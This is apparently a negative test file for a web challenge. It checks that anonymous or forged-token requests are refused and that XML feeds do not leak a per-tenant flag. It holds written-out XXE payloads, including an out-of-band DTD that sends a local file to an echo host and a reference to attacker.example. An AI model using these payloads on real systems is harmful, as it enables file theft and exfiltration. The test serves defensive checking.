import { assert, type Ctx } from '../../cli/harness.ts';

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  clean(
    await c.post('/api/feed', {
      xml: '<!DOCTYPE f [<!ENTITY x SYSTEM "file:///etc/licence">]><f>&x;</f>',
    }),
    'in-band entity',
  );
  const { address } = JSON.parse((await c.get('/__echo')).text) as { address: string };
  await c.req('/api/dtd', {
    method: 'PUT',
    body: JSON.stringify({
      dtd:
        '<!ENTITY % file SYSTEM "file:///etc/licence">\n<!ENTITY % send SYSTEM "http://' +
        address +
        '/?d=%file;">\n%send;',
    }),
  });
  await c.post('/api/feed', {
    xml: '<!DOCTYPE feed [<!ENTITY % ext SYSTEM "http://attacker.example/x.dtd"> %ext;]><feed/>',
  });
  clean(await c.get('/__echo'), 'parameter reference inside a literal is not expanded');
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
